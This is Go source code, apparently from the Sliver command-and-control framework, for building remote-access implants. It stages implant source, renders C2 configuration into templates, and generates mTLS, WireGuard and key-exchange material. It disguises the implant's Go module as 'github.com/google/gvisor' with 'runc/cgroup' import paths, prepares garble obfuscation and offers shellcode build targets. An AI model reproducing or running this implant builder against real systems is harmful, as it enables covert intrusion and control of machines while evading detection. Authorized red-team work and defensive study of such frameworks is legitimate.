func sliverStagedPath(pkgDir, fsPath, name string, config *clientpb.ImplantConfig) (string, bool) {
	if (name == "main.c" || name == "main.h") && !config.IsSharedLib && !config.IsShellcode {
		return "", false
	}
	if name == "main.go" || name == "main.c" || name == "main.h" {
		return filepath.Join(pkgDir, name), true
	}
	return filepath.Join(pkgDir, "implant", "sliver", fsPath), true
}

func sliverMaterialPath(config *gogo.GoConfig) string {
	return filepath.Join(config.ProjectDir, "inputs", "sliver-material.json")
}

func cleanupFailedSliverWorkspace(goConfig *gogo.GoConfig, config *clientpb.ImplantConfig, name string, buildErr *error) {
	if buildErr == nil || *buildErr == nil || goConfig == nil || goConfig.ProjectDir == "" {
		return
	}
	placeholder := filepath.Join(goConfig.ProjectDir, "bin", "failed")
	if err := workspace.RemoveOutputWorkspace(assets.GetRootAppDir(), config.GOOS, config.GOARCH, name, placeholder); err != nil {
		buildLog.Warnf("failed to remove private build workspace after error: %v", err)
	}
}

// renderSliverGoCode prepares workspace protobufs and selects their runtime
// before applying Sliver's source renderer to the private staged copy.
//
//nolint:gocyclo // Keep per-build workspace staging and failure cleanup in one lifecycle.
func renderSliverGoCode(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, goConfig *gogo.GoConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (string, error) {
	if ctx == nil {
		return "", fmt.Errorf("missing build context")
	}
	if err := ctx.Err(); err != nil {
		return "", err
	}
	target := fmt.Sprintf("%s/%s", config.GOOS, config.GOARCH)
	if _, ok := gogo.ValidCompilerTargets(*goConfig)[target]; !ok {
		return "", fmt.Errorf("invalid compiler target: %s", target)
	}
	if name == "" {
		return "", fmt.Errorf("name cannot be empty")
	}
	if build == nil {
		return "", fmt.Errorf("implant build material is missing")
	}

	buildLog.Debugf("Generating new sliver binary '%s'", name)
	pbC2Implant = models.RandomizeImplantConfig(pbC2Implant, config.GOOS, config.GOARCH)

	project, err := workspace.New(assets.GetRootAppDir(), config.GOOS, config.GOARCH, name)
	if err != nil {
		return "", fmt.Errorf("create Sliver build workspace: %w", err)
	}
	staged := false
	defer func() {
		if !staged {
			_ = project.Remove()
		}
	}()
	goConfig.ProjectDir = project.Root
	if err := prepareGarbleBuild(goConfig); err != nil {
		return "", err
	}
	srcDir := project.SourceDir
	// Generate workspace protobufs and stage their helpers before rendering the implant.
	if err := assets.SetupGoPathContext(ctx, srcDir, config.IncludeDNS); err != nil {
		return "", fmt.Errorf("setup implant source in %s: %w", srcDir, err)
	}
	if err := recordImplantProtobufGeneration(project, config.IncludeDNS); err != nil {
		return "", err
	}
	err = util.ChmodR(srcDir, 0600, 0700) // Ensures src code files are writable
	if err != nil {
		buildLog.Errorf("fs perms: %v", err)
		return "", err
	}

	sliverPkgDir := srcDir // "main"
	err = os.MkdirAll(sliverPkgDir, 0700)
	if err != nil {
		return "", err
	}

	// Stage the embedded core and select its static protobuf runtime. Rendering
	// and source selection mutate only this private per-build copy.
	err = fs.WalkDir(implant.FS, ".", func(fsPath string, f fs.DirEntry, walkErr error) error {
		if walkErr != nil {
			return walkErr
		}
		if err := ctx.Err(); err != nil {
			return err
		}
		if f.IsDir() {
			return nil
		}
		dest, include := sliverStagedPath(sliverPkgDir, fsPath, f.Name(), config)
		if !include {
			return nil
		}
		data, err := implant.FS.ReadFile(fsPath)
		if err != nil {
			return err
		}
		if path.Ext(f.Name()) == ".go" {
			data, err = protogen.RewriteRuntimeImports(fsPath, data)
			if err != nil {
				return err
			}
		}
		if err := os.MkdirAll(filepath.Dir(dest), 0700); err != nil {
			return err
		}
		return os.WriteFile(dest, data, 0600)
	})
	if err != nil {
		return "", fmt.Errorf("copy Sliver core source: %w", err)
	}
	material, err := protojson.Marshal(build)
	if err != nil {
		return "", fmt.Errorf("encode Sliver build material: %w", err)
	}
	material, err = json.Marshal(struct {
		Version int             `json:"version"`
		Build   json.RawMessage `json:"build"`
	}{Version: 1, Build: material})
	if err != nil {
		return "", fmt.Errorf("encode Sliver material envelope: %w", err)
	}
	if _, err := project.WriteInput("sliver-material.json", material); err != nil {
		return "", fmt.Errorf("write Sliver build material: %w", err)
	}

	err = fs.WalkDir(implant.FS, ".", func(fsPath string, f fs.DirEntry, walkErr error) error {
		if walkErr != nil {
			return walkErr
		}
		if err := ctx.Err(); err != nil {
			return err
		}
		if f.IsDir() {
			return nil
		}
		sliverCodePath, include := sliverStagedPath(sliverPkgDir, fsPath, f.Name(), config)
		if !include {
			return nil
		}
		if !slices.Contains([]string{".go", ".c", ".h"}, path.Ext(f.Name())) {
			return nil
		}
		sliverGoCodeRaw, err := os.ReadFile(sliverCodePath)
		if err != nil {
			return fmt.Errorf("read staged Sliver source %s: %w", fsPath, err)
		}
		sliverGoCode := string(sliverGoCodeRaw)

		encoderStruct := utilEncoders.EncodersList{
			Base32EncoderID:  encoders.Base32EncoderID,
			Base58EncoderID:  encoders.Base58EncoderID,
			Base64EncoderID:  encoders.Base64EncoderID,
			EnglishEncoderID: encoders.EnglishEncoderID,
			GzipEncoderID:    encoders.GzipEncoderID,
			HexEncoderID:     encoders.HexEncoderID,
			PNGEncoderID:     encoders.PNGEncoderID,
		}

		// --------------
		// Render Code
		// --------------
		buf := bytes.NewBuffer([]byte{})
		buildLog.Debugf("[render] %s -> %s", f.Name(), sliverCodePath)

		sliverCode := template.New("sliver")
		sliverCode, err = sliverCode.Funcs(template.FuncMap{
			"GenerateUserAgent": func() string {
				return pbC2Implant.UserAgent
			},
		}).Parse(sliverGoCode)
		if err != nil {
			buildLog.Errorf("Template parsing error %s", err)
			return err
		}
		err = sliverCode.Execute(buf, struct {
			Name                string
			Config              *clientpb.ImplantConfig
			Build               *clientpb.ImplantBuild
			HTTPC2ImplantConfig *clientpb.HTTPC2ImplantConfig
			Encoders            utilEncoders.EncodersList
		}{
			name,
			config,
			build,
			pbC2Implant,
			encoderStruct,
		})
		if err != nil {
			buildLog.Errorf("Template execution error %s", err)
			return err
		}

		// Render canaries
		if len(config.CanaryDomains) > 0 {
			buildLog.Debugf("Canary domain(s): %v", config.CanaryDomains)
		}
		canaryTemplate := template.New("canary").Delims("[[", "]]")
		canaryGenerator := &CanaryGenerator{
			ImplantName:   name,
			ParentDomains: config.CanaryDomains,
		}
		canaryTemplate, err = canaryTemplate.Funcs(template.FuncMap{
			"GenerateCanary": canaryGenerator.GenerateCanary,
		}).Parse(buf.String())
		if err != nil {
			return err
		}
		rendered := bytes.NewBuffer(nil)
		err = canaryTemplate.Execute(rendered, canaryGenerator)
		if err != nil {
			buildLog.Debugf("Failed to render go code: %s", err)
			return err
		}
		return os.WriteFile(sliverCodePath, rendered.Bytes(), 0600)
	})
	if err != nil {
		return "", err
	}

	// Render encoder assets
	renderNativeEncoderAssets(build, config, sliverPkgDir)
	if config.TrafficEncodersEnabled {
		renderTrafficEncoderAssets(build, config, sliverPkgDir)
	}

	// Render GoMod
	buildLog.Info("Rendering go.mod file ...")
	goModPath := filepath.Join(sliverPkgDir, "go.mod")
	err = os.WriteFile(goModPath, []byte(implant.GoMod), 0600)
	if err != nil {
		return "", err
	}
	goSumPath := filepath.Join(sliverPkgDir, "go.sum")
	err = os.WriteFile(goSumPath, []byte(implant.GoSum), 0600)
	if err != nil {
		return "", err
	}
	// Render vendor dir
	err = fs.WalkDir(implant.Vendor, ".", func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if err := ctx.Err(); err != nil {
			return err
		}

		if d.IsDir() {
			return os.MkdirAll(filepath.Join(sliverPkgDir, path), 0700)
		}

		contents, err := implant.Vendor.ReadFile(path)
		if err != nil {
			return err
		}

		return os.WriteFile(filepath.Join(sliverPkgDir, path), contents, 0600)
	})
	if err != nil {
		buildLog.Errorf("Failed to copy vendor directory %v", err)
		return "", err
	}
	buildLog.Debugf("Created %s", goModPath)

	if !config.Debug {
		goPackage := "github.com/google/gvisor"
		if config.GoPackage != "" {
			err := module.CheckPath(config.GoPackage)
			if err != nil {
				buildLog.Warnf("Invalid Go package path '%s', using default '%s'", config.GoPackage, goPackage)
			} else {
				goPackage = config.GoPackage
			}
		}
		modResult, err := goname.RenameModule(sliverPkgDir, goPackage)
		if err != nil {
			buildLog.Errorf("Failed to rename module: %s", err)
			return "", err
		}
		buildLog.Infof("Renamed module: %s -> %s (go.mod updated: %v)", modResult.OldModule, modResult.NewModule, modResult.GoModUpdated)

		// Rename Import Paths
		buildLog.Infof("Renaming import paths ...")
		oldImportPrefix := path.Join(modResult.NewModule, "implant", "sliver", "source")
		newImportPrefix := path.Join(modResult.NewModule, "runc", "cgroup")
		importResult, err := goname.RenameImport(sliverPkgDir, oldImportPrefix, newImportPrefix)
		if err != nil {
			buildLog.Errorf("Failed to rename imports: %s", err)
			return "", err
		}
		buildLog.Infof("Renamed imports (%d files updated)", importResult.FilesUpdated)
	}

	if err := recordGarbleBuild(project, goConfig); err != nil {
		return "", err
	}
	staged = true
	return sliverPkgDir, nil
}

// renderTrafficEncoderAssets - Copies and compresses any enabled WASM traffic encoders
func renderTrafficEncoderAssets(_ *clientpb.ImplantBuild, config *clientpb.ImplantConfig, sliverPkgDir string) {
	buildLog.Infof("Rendering traffic encoder assets ...")
	encoderAssetsPath := filepath.Join(sliverPkgDir, "implant", "sliver", "source", "encoders", "assets")
	for _, asset := range config.Assets {
		if !strings.HasSuffix(asset.Name, ".wasm") {
			continue
		}
		wasm, err := encoders.TrafficEncoderFS.ReadFile(asset.Name)
		if err != nil {
			buildLog.Errorf("Failed to read %s: %v", asset.Name, err)
			continue
		}
		saveAssetPath := filepath.Join(encoderAssetsPath, filepath.Base(asset.Name))
		compressedWasm, _ := encoders.Gzip.Encode(wasm)
		buildLog.Infof("Embed traffic encoder %s (%s, %s compressed)",
			asset.Name, util.ByteCountBinary(int64(len(wasm))), util.ByteCountBinary(int64(len(compressedWasm))))
		err = os.WriteFile(saveAssetPath, compressedWasm, 0600)
		if err != nil {
			buildLog.Errorf("Failed to write %s: %v", saveAssetPath, err)
			continue
		}
	}
}

// renderNativeEncoderAssets - Render native encoder assets such as the english dictionary file
func renderNativeEncoderAssets(_ *clientpb.ImplantBuild, _ *clientpb.ImplantConfig, sliverPkgDir string) {
	buildLog.Infof("Rendering native encoder assets ...")
	encoderAssetsPath := filepath.Join(sliverPkgDir, "implant", "sliver", "source", "encoders", "assets")

	// English assets
	dictionary := renderImplantEnglish()
	dictionaryPath := filepath.Join(encoderAssetsPath, "english.gz")
	data := []byte(strings.Join(dictionary, "\n"))
	compressedData, _ := encoders.Gzip.Encode(data)
	buildLog.Infof("Embed english dictionary (%s, %s compressed)",
		util.ByteCountBinary(int64(len(data))), util.ByteCountBinary(int64(len(compressedData))))
	err := os.WriteFile(dictionaryPath, compressedData, 0600)
	if err != nil {
		buildLog.Errorf("Failed to write %s: %v", dictionaryPath, err)
	}
}

// renderImplantEnglish - Render the english dictionary file, ensures that the returned dictionary
// contains at least one word that will encode to a given byte value (0-255). There is also a default
// dictionary that we'll try to overwrite (the default one is in the git repo).
func renderImplantEnglish() []string {
	allWords := assets.English() // 178,543 words -> server/assets/fs/english.txt
	meRiCaN := cases.Title(language.AmericanEnglish)
	for i := 0; i < len(allWords); i++ {
		switch util.Intn(3) {
		case 0:
			allWords[i] = strings.ToUpper(allWords[i])
		case 1:
			allWords[i] = strings.ToLower(allWords[i])
		case 2:
			allWords[i] = meRiCaN.String(allWords[i])
		}
	}

	// Calculate the sum for each word
	allWordsDictionary := map[int][]string{}
	for _, word := range allWords {
		word = strings.TrimSpace(word)
		sum := utilEncoders.SumWord(word)
		allWordsDictionary[sum] = append(allWordsDictionary[sum], word)
	}

	// Shuffle the words for each byte value
	for byteValue := 0; byteValue < 256; byteValue++ {
		util.Shuffle(len(allWordsDictionary[byteValue]), func(i, j int) {
			allWordsDictionary[byteValue][i], allWordsDictionary[byteValue][j] = allWordsDictionary[byteValue][j], allWordsDictionary[byteValue][i]
		})
	}

	// Build the implant's dictionary, two words per-byte value
	implantDictionary := []string{}
	for byteValue := 0; byteValue < 256; byteValue++ {
		wordsForByteValue := allWordsDictionary[byteValue]
		implantDictionary = append(implantDictionary, wordsForByteValue[0])
		if 1 < len(wordsForByteValue) {
			implantDictionary = append(implantDictionary, wordsForByteValue[1])
		}
	}
	return implantDictionary
}

// GenerateConfig - Generate the keys/etc for the implant
func GenerateConfig(name string, implantConfig *clientpb.ImplantConfig) (*clientpb.ImplantBuild, error) {
	return SliverCoreAdapter{}.Prepare(name, implantConfig)
}

func (SliverCoreAdapter) generateConfig(name string, implantConfig *clientpb.ImplantConfig) (*clientpb.ImplantBuild, error) {
	var err error

	// Cert PEM encoded certificates
	serverCACert, _, _ := certs.GetCertificateAuthorityPEM(certs.MtlsServerCA)
	sliverCert, sliverKey, err := certs.MtlsC2ImplantGenerateECCCertificate(name)
	if err != nil {
		return nil, err
	}

	build := clientpb.ImplantBuild{
		Name: name,
	}

	// Generate an independent hybrid KEM identity and authentication keys.
	implantKeyPair, err := cryptography.RandomHybridKeyPair()
	if err != nil {
		return nil, err
	}
	authSecret, err := RandomBuildSecret()
	if err != nil {
		return nil, err
	}
	if err := populateEnvelopeSigningMaterial(&build); err != nil {
		return nil, err
	}
	serverKeyPair := cryptography.HybridServerKeyPair()
	digest := sha256.Sum256([]byte(implantKeyPair.Public))
	build.PeerPublicKey = implantKeyPair.Public
	build.PeerPublicKeyDigest = hex.EncodeToString(digest[:])
	build.PeerPrivateKey = implantKeyPair.Private
	build.PeerPublicKeySignature, err = cryptography.EnvelopeServerSignPeerKey([]byte(implantKeyPair.Public))
	if err != nil {
		return nil, err
	}
	build.HybridServerPublicKey = serverKeyPair.Public
	build.KeyExchangeAuthSecret = authSecret
	build.EnvelopeServerPublicKey, err = cryptography.EnvelopeServerPublicKey()
	if err != nil {
		return nil, err
	}

	// MTLS keys
	if models.IsC2Enabled([]string{"mtls"}, implantConfig.C2) {
		build.MtlsCACert = string(serverCACert)
		build.MtlsCert = string(sliverCert)
		build.MtlsKey = string(sliverKey)
	}

	// Generate wg Keys as needed
	if models.IsC2Enabled([]string{"wg"}, implantConfig.C2) {
		if strings.TrimSpace(implantConfig.WGPeerTunIP) == "" {
			uniqueIP, implantPrivKey, _, err := GenerateUniqueWGPeerKeys()
			if err != nil {
				return nil, fmt.Errorf("failed to generate wireguard peer tunnel IP: %w", err)
			}
			implantConfig.WGPeerTunIP = uniqueIP
			build.WGImplantPrivKey = implantPrivKey
		} else {
			implantPrivKey, _, err := certs.ImplantGenerateWGKeys(implantConfig.WGPeerTunIP)
			if err != nil {
				return nil, err
			}
			build.WGImplantPrivKey = implantPrivKey
		}
		_, serverPubKey, err := certs.GetWGServerKeys()
		if err != nil {
			return nil, fmt.Errorf("failed to embed implant wg keys: %s", err)
		}
		build.WGServerPubKey = serverPubKey
	}

	build.Stage = false

	return &build, nil
}

// Platform specific ENV VARS take precedence over generic
func getCrossCompilersFromEnv(targetGoos string, targetGoarch string) (string, string) {
	var cc string
	var cxx string

	TARGET_GOOS := strings.ToUpper(targetGoos)

	// Get Defaults
	if targetGoarch == "amd64" {
		if os.Getenv(fmt.Sprintf(SliverPlatformCC64EnvVar, TARGET_GOOS)) != "" {
			cc = os.Getenv(fmt.Sprintf(SliverPlatformCC64EnvVar, TARGET_GOOS))
		}
		if cc == "" {
			cc = os.Getenv(SliverCC64EnvVar)
		}
		if os.Getenv(fmt.Sprintf(SliverPlatformCXX64EnvVar, TARGET_GOOS)) != "" {
			cc = os.Getenv(fmt.Sprintf(SliverPlatformCXX64EnvVar, TARGET_GOOS))
		}
		if cxx == "" {
			cxx = os.Getenv(SliverCXX64EnvVar)
		}
	}
	if targetGoarch == "386" {
		cc = os.Getenv(SliverCC32EnvVar)
		if os.Getenv(fmt.Sprintf(SliverPlatformCC32EnvVar, TARGET_GOOS)) != "" {
			cc = os.Getenv(fmt.Sprintf(SliverPlatformCC32EnvVar, TARGET_GOOS))
		}
		cxx = os.Getenv(SliverCXX64EnvVar)
		if os.Getenv(fmt.Sprintf(SliverPlatformCXX32EnvVar, TARGET_GOOS)) != "" {
			cc = os.Getenv(fmt.Sprintf(SliverPlatformCXX32EnvVar, TARGET_GOOS))
		}
	}
	return cc, cxx
}

func findCrossCompilers(targetGOOS string, targetGOARCH string) (string, string) {

	// Get CC and CXX from ENV -- First Priority
	cc, cxx := getCrossCompilersFromEnv(targetGOOS, targetGOARCH)
	if cc != "" && cxx != "" {
		buildLog.Debugf("CC and CXX found in ENV: cc=%s, cxx=%s", cc, cxx)
		return cc, cxx
	}

	// Server config file -- Second Priority
	serverConfig := configs.GetServerConfig()
	if serverConfig != nil {
		if cc == "" {
			if value, ok := serverConfig.CC[fmt.Sprintf("%s/%s", targetGOOS, targetGOARCH)]; ok {
				cc = value
			} else {
				buildLog.Debugf("CC for %s/%s not found in ENV or server config", targetGOOS, targetGOARCH)
			}
		}
		if cxx == "" {
			if value, ok := serverConfig.CXX[fmt.Sprintf("%s/%s", targetGOOS, targetGOARCH)]; ok {
				cxx = value
			} else {
				buildLog.Debugf("CXX for %s/%s not found in ENV or server config", targetGOOS, targetGOARCH)
			}
		}
		if cc != "" && cxx != "" {
			buildLog.Debugf("CC and CXX found in ENV/server config: cc=%s, cxx=%s", cc, cxx)
			return cc, cxx
		}
	}

	// Defaults -- Tertiary Priority
	// Darwin/zig doesn't work :( maybe it will in the future though
	if targetGOOS != DARWIN && (cc == "" || cxx == "") {
		zigTarget := map[string]string{
			"windows/amd64": "x86_64-windows-gnu",
			"windows/arm64": "aarch64-windows-gnu",
			"windows/386":   "x86-windows-gnu",
			"linux/amd64":   "x86_64-linux-musl",
			"linux/386":     "x86-linux-musl",
			"linux/arm64":   "aarch64-linux-musl",
			"linux/ppc64":   "powerpc64le-linux-musl",
		}[fmt.Sprintf("%s/%s", targetGOOS, targetGOARCH)]

		zigDir := assets.GetZigDir()
		if cc == "" {
			buildLog.Debugf("Using default zig cc for %s/%s", targetGOOS, targetGOARCH)
			cc = fmt.Sprintf("%s cc -target %s", filepath.Join(zigDir, "zig"), zigTarget)

		}
		if cxx == "" {
			buildLog.Debugf("Using default zig cxx for %s/%s", targetGOOS, targetGOARCH)
			cxx = fmt.Sprintf("%s c++ -target %s", filepath.Join(zigDir, "zig"), zigTarget)
		}
	}
	// Try to use OSXCross for cross-compiling to Darwin
	if targetGOOS == DARWIN && runtime.GOOS != DARWIN {
		if targetGOARCH == "amd64" && cc == "" {
			buildLog.Debugf("Using default osxcross cc/cxx for %s/%s", targetGOOS, targetGOARCH)
			cc = "/opt/osxcross/target/bin/o64-clang"
			if cxx == "" {
				cxx = cc
			}
		}
		if targetGOARCH == "arm64" && cc == "" {
			buildLog.Debugf("Using default osxcross cc/cxx for %s/%s", targetGOOS, targetGOARCH)
			cc = "/opt/osxcross/bin/aarch64-apple-darwin25-clang"
			if cxx == "" {
				cxx = cc
			}
		}
	}

	// Ensure all zig invocations have prefix maps applied (prevents absolute
	// paths under the Sliver zig dir from leaking into artifacts).
	cc = ensureZigPrefixMap(cc)
	cxx = ensureZigPrefixMap(cxx)

	return cc, cxx
}

// compilerCommandAvailable checks the executable at the start of a compiler
// command. A configured command may include flags (as Zig's defaults do), but
// a nonempty command string alone does not mean the compiler is installed.
func compilerCommandAvailable(command string) bool {
	fields := strings.Fields(command)
	if len(fields) == 0 {
		return false
	}
	_, err := exec.LookPath(fields[0])
	return err == nil
}

// GetCompilerTargets - This function attempts to determine what we can reasonably target
func GetCompilerTargets() []*clientpb.CompilerTarget {
	targets := []*clientpb.CompilerTarget{}

	// EXE - Any server should be able to target EXEs of each platform
	for longPlatform := range SupportedCompilerTargets {
		platform := strings.SplitN(longPlatform, "/", 2)
		targets = append(targets, &clientpb.CompilerTarget{
			GOOS:   platform[0],
			GOARCH: platform[1],
			Format: clientpb.OutputFormat_EXECUTABLE,
		})
	}

	// SHARED_LIB/GO_ARCHIVE - Determine if we can probably build cgo artifacts
	for longPlatform := range SupportedCompilerTargets {
		platform := strings.SplitN(longPlatform, "/", 2)

		// We can always build our own platform
		if runtime.GOOS == platform[0] {
			targets = append(targets, &clientpb.CompilerTarget{
				GOOS:   platform[0],
				GOARCH: platform[1],
				Format: clientpb.OutputFormat_SHARED_LIB,
			})
			targets = append(targets, &clientpb.CompilerTarget{
				GOOS:   platform[0],
				GOARCH: platform[1],
				Format: clientpb.OutputFormat_GO_ARCHIVE,
			})
			continue
		}

		// Cross-compile with the right configuration
		if runtime.GOOS == LINUX || runtime.GOOS == DARWIN {
			cc, _ := findCrossCompilers(platform[0], platform[1])
			if compilerCommandAvailable(cc) {
				if runtime.GOOS == DARWIN && platform[0] == LINUX && platform[1] == "386" {
					continue // Darwin can't target 32-bit Linux, even with a cc/cxx
				}
				targets = append(targets, &clientpb.CompilerTarget{
					GOOS:   platform[0],
					GOARCH: platform[1],
					Format: clientpb.OutputFormat_SHARED_LIB,
				})
				targets = append(targets, &clientpb.CompilerTarget{
					GOOS:   platform[0],
					GOARCH: platform[1],
					Format: clientpb.OutputFormat_GO_ARCHIVE,
				})
			}
		}

	}

	// SERVICE - Can generate service executables for Windows targets only
	for longPlatform := range SupportedCompilerTargets {
		platform := strings.SplitN(longPlatform, "/", 2)
		if platform[0] != WINDOWS {
			continue
		}

		targets = append(targets, &clientpb.CompilerTarget{
			GOOS:   platform[0],
			GOARCH: platform[1],
			Format: clientpb.OutputFormat_SERVICE,
		})
	}

	// SHELLCODE
	// - Windows: Donut
	// - macOS: beignet (darwin/arm64 only)
	// - Linux: malasada (linux/{amd64,arm64} only)
	for longPlatform := range SupportedCompilerTargets {
		platform := strings.SplitN(longPlatform, "/", 2)
		switch platform[0] {
		case WINDOWS:
			if platform[1] != "amd64" && platform[1] != "386" {
				continue
			}
			targets = append(targets, &clientpb.CompilerTarget{
				GOOS:   platform[0],
				GOARCH: platform[1],
				Format: clientpb.OutputFormat_SHELLCODE,
			})
		case DARWIN:
			if platform[1] != "arm64" {
				continue
			}

			// We can always try to build our own platform.
			if runtime.GOOS == platform[0] {
				targets = append(targets, &clientpb.CompilerTarget{
					GOOS:   platform[0],
					GOARCH: platform[1],
					Format: clientpb.OutputFormat_SHELLCODE,
				})
				continue
			}

			// Cross-compile with the right configuration (same requirements as a darwin shared library build).
			if runtime.GOOS == LINUX || runtime.GOOS == DARWIN {
				cc, _ := findCrossCompilers(platform[0], platform[1])
				if cc != "" {
					targets = append(targets, &clientpb.CompilerTarget{
						GOOS:   platform[0],
						GOARCH: platform[1],
						Format: clientpb.OutputFormat_SHELLCODE,
					})
				}
			}
		case LINUX:
			if platform[1] != "amd64" && platform[1] != "arm64" {
				continue
			}

			// We can always try to build our own platform.
			if runtime.GOOS == platform[0] {
				targets = append(targets, &clientpb.CompilerTarget{
					GOOS:   platform[0],
					GOARCH: platform[1],
					Format: clientpb.OutputFormat_SHELLCODE,
				})
				continue
			}

			// Cross-compile with the right configuration (same requirements as a linux shared library build).
			if runtime.GOOS == LINUX || runtime.GOOS == DARWIN {
				cc, _ := findCrossCompilers(platform[0], platform[1])
				if cc != "" {
					targets = append(targets, &clientpb.CompilerTarget{
						GOOS:   platform[0],
						GOARCH: platform[1],
						Format: clientpb.OutputFormat_SHELLCODE,
					})
				}
			}
		}
	}

	return targets
}

// GetCrossCompilers - Get information about the server's cross-compiler configuration
func GetCrossCompilers() []*clientpb.CrossCompiler {
	compilers := []*clientpb.CrossCompiler{}
	for longPlatform := range SupportedCompilerTargets {
		platform := strings.SplitN(longPlatform, "/", 2)
		if runtime.GOOS == platform[0] {
			continue
		}
		cc, cxx := findCrossCompilers(platform[0], platform[1])
		if cc != "" {
			compilers = append(compilers, &clientpb.CrossCompiler{
				TargetGOOS:   platform[0],
				TargetGOARCH: platform[1],
				CCPath:       cc,
				CXXPath:      cxx,
			})
		}
	}
	return compilers
}

// GetUnsupportedTargets - Get compiler targets that are not "supported" on this platform
func GetUnsupportedTargets() []*clientpb.CompilerTarget {
	appDir := assets.GetRootAppDir()
	distList := gogo.GoToolDistList(gogo.GoConfig{
		GOCACHE:    gogo.GetGoCache(appDir),
		GOMODCACHE: gogo.GetGoModCache(appDir),
		GOROOT:     gogo.GetGoRootDir(appDir),
	})
	targets := []*clientpb.CompilerTarget{}
	for _, dist := range distList {
		if _, ok := SupportedCompilerTargets[dist]; ok {
			continue
		}
		parts := strings.SplitN(dist, "/", 2)
		if len(parts) != 2 {
			continue
		}
		targets = append(targets, &clientpb.CompilerTarget{
			GOOS:   parts[0],
			GOARCH: parts[1],
			Format: clientpb.OutputFormat_EXECUTABLE,
		})
	}
	return targets
}

func getGoProxy() string {
	serverConfig := configs.GetServerConfig()
	if serverConfig.GoProxy != "" {
		buildLog.Debugf("Using GOPROXY from server config = %s", serverConfig.GoProxy)
		return serverConfig.GoProxy
	}
	value, present := os.LookupEnv("GOPROXY")
	if present {
		buildLog.Debugf("Using GOPROXY from env: %s", value)
		return value
	}
	const defaultGoProxy = "off"
	buildLog.Debugf("No GOPROXY setting found, default to %s", defaultGoProxy)
	return defaultGoProxy
}

func getGoHttpProxy() string {
	value, present := os.LookupEnv("HTTP_PROXY")
	if present {
		buildLog.Debugf("Using HTTP_PROXY from env: %s", value)
		return value
	}
	buildLog.Debugf("No HTTP_PROXY found")
	return ""
}

func getGoHttpsProxy() string {
	value, present := os.LookupEnv("HTTPS_PROXY")
	if present {
		buildLog.Debugf("Using HTTPS_PROXY from env: %s", value)
		return value
	}
	buildLog.Debugf("No HTTPS_PROXY found")
	return ""
}

const (
	allGoPrivate = "*"
)
